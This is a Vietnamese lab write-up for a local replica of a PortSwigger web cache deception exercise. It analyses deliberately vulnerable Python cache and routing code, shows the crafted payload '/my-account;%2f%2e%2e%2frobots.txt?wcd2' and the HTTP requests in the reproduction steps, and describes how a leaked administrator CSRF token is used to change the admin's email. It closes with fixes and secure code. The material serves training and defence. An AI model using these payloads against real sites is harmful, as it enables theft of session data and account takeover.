# Exploiting exact-match cache rules for web cache deception

## 1. Nguồn gốc và mục tiêu

Lab local này mô phỏng bài [Exploiting exact-match cache rules for web cache deception](https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-exact-match-cache-rules) của PortSwigger Web Security Academy.

Mục tiêu là chứng minh một lỗi **web cache deception** xảy ra khi origin server và web cache không diễn giải cùng một URL theo cùng một cách. Origin tưởng rằng request đang truy cập tài khoản động `/my-account`, trong khi cache lại chuẩn hóa URL đó thành đường dẫn tĩnh `/robots.txt`. Vì response tài khoản chứa CSRF token và bị đánh dấu là public, attacker có thể đọc lại response của administrator từ cache mà không cần cookie administrator.

Đây là bản white-box để học source code và data flow. Lab cố ý giữ lại đoạn code dễ bị lỗi; file [`secure-reference.py`](secure-reference.py) chứa các pattern an toàn để đối chiếu.

## 2. Build và truy cập lab

Mở terminal tại thư mục chứa `docker-compose.yml` của lab:

```powershell
docker compose up --build -d
docker compose ps
```

Truy cập:

```text
Lab:            http://localhost:3210
Exploit server: http://localhost:8894
```

Tài khoản luyện tập:

```text
Username: wiener
Password: peter
```

Khi muốn dừng lab:

```powershell
docker compose down
```


## 3. Phân tích source và root cause

### 3.1. Xác định các thành phần trong data flow

Luồng xử lý có bốn thành phần chính:

| Thành phần | Trong source | Vai trò |
| --- | --- | --- |
| Untrusted input | `request.raw_path` | Attacker kiểm soát path và query string gửi tới server. |
| Cache parser | [`cache_normalize()`](app.py#L78) và [`cache_key()`](app.py#L88) | Decode, loại bỏ một phần delimiter, normalize dot-segment rồi tạo cache key. |
| Origin routing | [`account()`](app.py#L298) và [`robots()`](app.py#L308) | Chọn handler dựa trên raw path, không dựa trên cùng canonical path với cache. |
| Dangerous sink | [`cache_store()`](app.py#L108) và header `Cache-Control` tại [`account()`](app.py#L304) | Lưu toàn bộ response động vào public cache và phục vụ lại cho request khác. |

Điểm quan trọng là không phải chỉ một dòng code tạo ra lỗ hổng. Lỗ hổng xuất hiện do **sự không nhất quán giữa hai pipeline**:

```text
raw URL
 ├─ origin pipeline: kiểm tra raw path → account handler → response chứa session data/CSRF
 └─ cache pipeline: decode + bỏ semicolon parameter + normalize ../ → key /robots.txt
```

### 3.2. Untrusted input đi vào source nào?

Input không tin cậy bắt đầu từ URL path mà attacker gửi. Trong lab, request có dạng:

```http
GET /my-account;%2f%2e%2e%2frobots.txt?wcd2 HTTP/1.1
Host: localhost:3210
```

Trong code, `raw_path()` lấy trực tiếp path từ request:

```python
def raw_path(request):
    return request.raw_path.split("?", 1)[0]
```

Giá trị này được truyền vào hai nhánh khác nhau.

Nhánh thứ nhất là origin routing:

```python
variant = raw_path(request).startswith("/my-account;")
```

Origin chỉ nhìn vào prefix `/my-account;`. Vì vậy, request được xem là account variant. Sau đó response account được tạo từ user hiện tại:

```python
response = web.Response(
    text=layout("My account", account_html(user, variant)),
    content_type="text/html",
)
```

`account_html()` đưa dữ liệu gắn với session vào HTML, trong đó có CSRF token:

```python
<input type='hidden' name='csrf' value='{html.escape(user['csrf'])}'>
```

Nếu victim là administrator, response này chứa token của administrator. Đây là sensitive data dù nó không phải mật khẩu.

Nhánh thứ hai là cache key generation. Cùng raw path được truyền vào:

```python
def cache_key(request):
    query = request.query_string
    return cache_normalize(raw_path(request)) + (("?" + query) if query else "")
```

### 3.3. Cache parser hoạt động khác origin như thế nào?

`cache_normalize()` thực hiện ba thao tác nguy hiểm khi không đồng bộ với origin:

```python
def cache_normalize(path):
    decoded = unquote(path).replace("\\", "/")
    parts = decoded.split("/")

    if len(parts) > 1 and ";" in parts[1]:
        parts[1] = parts[1].split(";", 1)[0]
        decoded = "/".join(parts)

    normalized = posixpath.normpath(decoded)
    return normalized if normalized.startswith("/") else "/" + normalized
```

Với payload chính, cache xử lý tuần tự như sau:

1. `%2f` được decode thành `/`.
2. `%2e%2e` được decode thành `..`.
3. Dấu `;` trong segment đầu tiên bị tách bỏ bởi cache parser.
4. Path trở thành tương đương `/my-account/../robots.txt`.
5. `posixpath.normpath()` rút gọn dot-segment thành `/robots.txt`.
6. Query `?wcd2` được giữ lại để tạo cache key thử nghiệm riêng: `/robots.txt?wcd2`.

Origin không chạy cùng quy trình canonicalization này. Origin vẫn thấy raw path bắt đầu bằng `/my-account;` và gọi account handler. Vì vậy, **một request tạo ra account response nhưng được cache dưới tên giống resource tĩnh**.

### 3.4. Dangerous sink: response động bị ghi vào public cache

Sau khi account handler tạo response, đoạn code sau quyết định response có thể cache hay không:

```python
response.headers["Cache-Control"] = (
    "public" if variant else "private, no-store"
)
```

`variant` chỉ cần đúng khi raw path bắt đầu bằng `/my-account;`. Đây là lỗi ở authorization/cache policy: code tin rằng biến thể URL là một tài nguyên có thể public, mặc dù body vẫn được sinh từ session hiện tại.

Middleware sau đó kiểm tra header và lưu nguyên response:

```python
def cacheable(response):
    return response.status == 200 and response.headers.get("Cache-Control") == "public"


def cache_store(request, response):
    if request.method != "GET" or not cacheable(response):
        return

    CACHE[cache_key(request)] = {
        "status": response.status,
        "headers": dict(response.headers),
        "body": (response.body or b"").decode("utf-8", "replace"),
        "stored_at": time.time(),
    }
```

Đây là **sink nguy hiểm**: `CACHE[...]` lưu cả body HTML có CSRF token, nhưng key không chứa session cookie và không phân biệt administrator với attacker. Khi request sau đó tạo ra cùng normalized key, middleware trả lại body cũ:

```python
if entry:
    return serve_cached(entry)
```

Do đó, dữ liệu riêng tư bị biến thành dữ liệu public. CSRF token vẫn được kiểm tra đúng trong `change_email()`, nhưng token đã bị lộ qua cache nên attacker có thể dùng nó trong request POST hợp lệ.

### 3.5. Root cause chi tiết

Root cause có thể chia thành ba lỗi liên kết với nhau:

1. **Inconsistent URL parsing**: origin dùng raw path để route, còn cache decode và normalize path theo quy tắc khác. Hai thành phần không có một canonical representation chung.
2. **Over-broad cacheability decision**: chỉ cần thấy `/my-account;` là code gán `Cache-Control: public`, dù response vẫn chứa dữ liệu phụ thuộc session.
3. **Sensitive response stored without session isolation**: cache lưu toàn bộ body theo path/query, không gắn cache key với cookie hoặc user context.

Chỉ riêng việc có `;` hoặc `..` chưa đủ tạo thành lỗ hổng. Impact xuất hiện vì ba lỗi này nối tiếp nhau: attacker kiểm soát URL → origin trả account page → cache đặt tên entry như `robots.txt` → request không có cookie đọc được body của victim → CSRF token được dùng để thay đổi state.

### 3.6. Data flow của cuộc tấn công

```mermaid
flowchart TD
    A["Attacker-controlled path and query"] --> B["raw_path(request)"]
    B --> C["Origin check: startswith /my-account;"]
    C --> D["account handler uses current session"]
    D --> E["HTML contains administrator CSRF token"]
    B --> F["cache_key(request)"]
    F --> G["URL decode, remove semicolon parameter, normalize dot segments"]
    G --> H["Cache key becomes /robots.txt?wcd2"]
    E --> I["Cache-Control: public"]
    I --> J["cache_store saves complete response body"]
    H --> J
    J --> K["Later request without administrator cookie"]
    K --> L["Cache hit returns administrator HTML"]
    L --> M["Attacker extracts CSRF token"]
    M --> N["POST /my-account/change-email"]
    N --> O["Administrator email changes; lab solved"]
```

## 4. Reproduce

### Step 1 — Xác định account endpoint và sensitive token

Đăng nhập vào `http://localhost:3210` bằng `wiener:peter`, mở **My account**, rồi bắt request `GET /my-account` bằng Burp.

Response chứa account HTML và hidden input:

```html
<input type="hidden" name="csrf" value="csrf-wiener">
```

Đây là bằng chứng rằng endpoint trả dữ liệu phụ thuộc session. Form đổi email gửi token tới state-changing endpoint:

```http
POST /my-account/change-email HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: session=wiener

csrf=csrf-wiener&email=test@example.com
```

Mục đích của bước này là xác định dữ liệu cần bảo vệ và sink cuối cùng cần gọi. Ta chưa khai thác cache ở bước này.

### Step 2 — Xác nhận exact-match cache rule

Gửi request sau trong Burp Repeater:

```http
GET /robots.txt HTTP/1.1
Host: localhost:3210
```

Lần đầu response có `X-Cache: miss`; gửi lại cùng request sẽ nhận `X-Cache: hit`. Hai ảnh dưới đây là bằng chứng cache có exact-match entry cho `robots.txt`:

![Robots request creates a cache miss](evidence/step-2-cache-miss.png)

![The same robots request is served from cache](evidence/step-2-cache-hit.png)

Mục đích là tìm một tên resource tĩnh mà cache chắc chắn muốn lưu. `robots.txt` sẽ được dùng làm cache key đích, không phải vì file này chứa secret.

### Step 3 — Xác nhận delimiter discrepancy ở origin

Thử request:

```http
GET /my-account;abc.js HTTP/1.1
Host: localhost:3210
Cookie: session=wiener
```

Response trả về account page và `Cache-Control: public`. Ảnh minh chứng cho thấy origin coi path có prefix `/my-account;` là account variant:

![Semicolon variant returns the account page as public](evidence/step-3-semicolon-public.png)

Để đối chiếu, gửi:

```http
GET /my-account/abc HTTP/1.1
Host: localhost:3210
Cookie: session=wiener
```

Path này vẫn trả account page nhưng `Cache-Control: private, no-store`, vì nó không match điều kiện `startswith("/my-account;")`:

![Normal account path remains private](evidence/step-3-normal-path-private.png)

Dấu `;` được thử ở đây vì nó tạo ra khác biệt giữa hai parser: origin giữ lại thông tin để nhận diện account variant, còn cache parser có thể coi phần sau là path parameter và bỏ đi.

### Step 4 — Xác nhận cache normalize dot-segment

Thử một path có encoded slash và dot-segment:

```http
GET /aaa/..%2frobots.txt HTTP/1.1
Host: localhost:3210
```

Cache decode `%2f` thành `/`, sau đó normalize `/aaa/../robots.txt` thành `/robots.txt`. Bước này xác nhận cache có canonicalization khác với raw path mà origin nhìn thấy.

### Step 5 — Ghép payload cuối và giải thích từng thành phần

Payload cuối:

```text
/my-account;%2f%2e%2e%2frobots.txt?wcd2
```

Ta ghép payload từ các quan sát trước, thay vì bắt đầu bằng payload dài mà chưa biết cơ chế:

| Thành phần | Vì sao cần dùng | Kết quả trong lab |
| --- | --- | --- |
| `/my-account` | Buộc origin đi vào account handler | Response có HTML account và CSRF token. |
| `;` | Kích hoạt điều kiện `raw_path().startswith("/my-account;")` | Account response bị gán `Cache-Control: public`. |
| `%2f` | Biểu diễn `/` dưới dạng encoded slash | Sau decode, cache thấy separator mới. |
| `%2e%2e` | Biểu diễn `..` dưới dạng encoded dot-segment | Cho phép cache rút gọn đường dẫn bằng canonicalization. |
| `/robots.txt` | Đưa normalized path tới tên resource có cache rule | Cache lưu entry dưới dạng `/robots.txt?wcd2`. |
| `?wcd2` | Tạo cache key mới khi lặp lại thử nghiệm | Tránh đọc entry cũ và dễ quan sát miss/hit. |

Data flow cụ thể:

```text
/my-account;%2f%2e%2e%2frobots.txt?wcd2
        │
        ├─ origin: raw prefix /my-account; → account handler
        │           → response theo session victim
        │           → Cache-Control: public
        │
        └─ cache: decode → /my-account;/../robots.txt
                   bỏ phần ; → /my-account/../robots.txt
                   normalize .. → /robots.txt
                   giữ query → /robots.txt?wcd2
```

Khi administrator truy cập URL này, origin tạo response account của administrator nhưng cache lưu response dưới key giống resource tĩnh. Ảnh dưới đây cho thấy request payload trả account page và marker public cache:

![Final web cache deception payload reaches the account page](evidence/step-5-final-payload.png)

### Step 6 — Xác nhận response nhạy cảm đã bị cache

Sau khi victim đã truy cập payload, gửi lại đúng request nhưng bỏ cookie administrator:

```http
GET /my-account;%2f%2e%2e%2frobots.txt?wcd2 HTTP/1.1
Host: localhost:3210
```

Response phải có `X-Cache: hit` và body account. Điều này chứng minh cache trả lại response đã lưu thay vì tạo response mới theo session hiện tại:

![Cached account response is returned with X-Cache hit](evidence/step-6-cached-response.png)

Trong môi trường local, token minh họa là `csrf-admin`. Trong môi trường thực tế, attacker sẽ trích xuất token từ HTML rồi gửi request POST hợp lệ tới endpoint đổi email.

### Step 7 — Dùng Exploit server để hoàn tất lab

Mở `http://localhost:8894` hoặc bấm **Exploit server ↗** trên header lab. Giao diện có hai phần giống workflow của PortSwigger:

1. **Store exploit** lưu nội dung HTML của attacker.
2. **Deliver exploit to victim** mô phỏng administrator truy cập target path.

Form mặc định sử dụng:

```text
Victim target path: /my-account;%2f%2e%2e%2frobots.txt?wcd2
New administrator email: attacker@example.com
```

![Exploit server target path and delivery form](evidence/step-7-exploit-form.png)

Simulator thực hiện tuần tự:

1. GET payload bằng session administrator.
2. Nhận account response và lấy CSRF token.
3. POST `/my-account/change-email` với token vừa lấy.
4. Cập nhật email administrator.

Kết quả thành công hiển thị `victim_get: 200`, `victim_post: 200` và `solved: true`:

![Exploit server reports a successful delivery](evidence/step-7-delivery-result.png)

## 5. Cách fix và code an toàn

### 5.1. Nguyên tắc sửa lỗi

Fix cần xử lý cả policy và implementation:

1. Response account hoặc bất kỳ response nào phụ thuộc session phải là `private, no-store`.
2. Không dùng raw path để route trong khi cache dùng một cách canonicalize khác.
3. Dùng một canonicalization policy trước khi route và trước khi tạo cache key.
4. Từ chối path mơ hồ chứa delimiter hoặc encoded traversal thay vì đoán ý định của request.
5. Nếu vẫn cần cache, không lưu response có cookie-dependent data, CSRF token hoặc user-specific HTML.
6. Tiếp tục kiểm tra CSRF token ở state-changing endpoint. CSRF protection không thay thế cache isolation.

### 5.2. Đoạn code vulnerable và code an toàn đối chiếu

| Code vulnerable | Vấn đề | Code an toàn |
| --- | --- | --- |
| `raw_path(request).startswith("/my-account;")` | Route dựa trên raw path, không canonicalize cùng cache. | Canonicalize một lần và chỉ chấp nhận path chuẩn `/my-account`. |
| `Cache-Control: public` cho account variant | Response phụ thuộc session bị coi là public. | Luôn dùng `private, no-store` cho account response. |
| `CACHE[cache_key(request)] = body` | Lưu nguyên HTML có CSRF token theo path/query. | Không cache response account; nếu cache static, tách khỏi session-aware handler. |
| Cache bỏ delimiter và normalize `..` riêng | Origin và cache có hai cách hiểu URL. | Dùng cùng canonical path hoặc reject path mơ hồ. |

Code vulnerable trong lab nằm tại [`app.py`](app.py#L298), đặc biệt là quyết định public ở [`app.py`](app.py#L304) và sink lưu body ở [`app.py`](app.py#L108). Code tham khảo an toàn nằm tại [`secure-reference.py`](secure-reference.py#L6).

### 5.3. Vì sao code mới an toàn hơn?

- `canonicalize_path()` được gọi trước khi route, nên origin không còn nhận `/my-account;...` theo một nghĩa riêng trong khi cache nhận theo nghĩa khác.
- `;` và `\` bị reject thay vì bị một layer bỏ đi còn layer khác giữ lại.
- `safe_account_response()` không phụ thuộc việc URL có giống file tĩnh hay không; account HTML luôn có `private, no-store`.
- Handler chỉ chấp nhận canonical path chính xác `/my-account`, nên payload không thể biến account route thành một tên file cache được.
- CSRF token vẫn được kiểm tra ở POST, nhưng token không còn bị leak qua public cache.

File [`secure-reference.py`](secure-reference.py) chứa các helper tương ứng để đọc và so sánh với code vulnerable của lab. Đây là code tham khảo phòng thủ, không được Docker copy vào webroot của lab vulnerable.

## 6. Kết luận

Web cache deception không nhất thiết cần cache “đoán nhầm” một file vật lý. Chỉ cần cache và origin có cách parse/canonicalize URL khác nhau, attacker có thể làm cho response động được gắn với cache key của resource tĩnh. Nếu response đó chứa session data hoặc CSRF token, dữ liệu riêng tư có thể trở thành public và dẫn tới state-changing action.
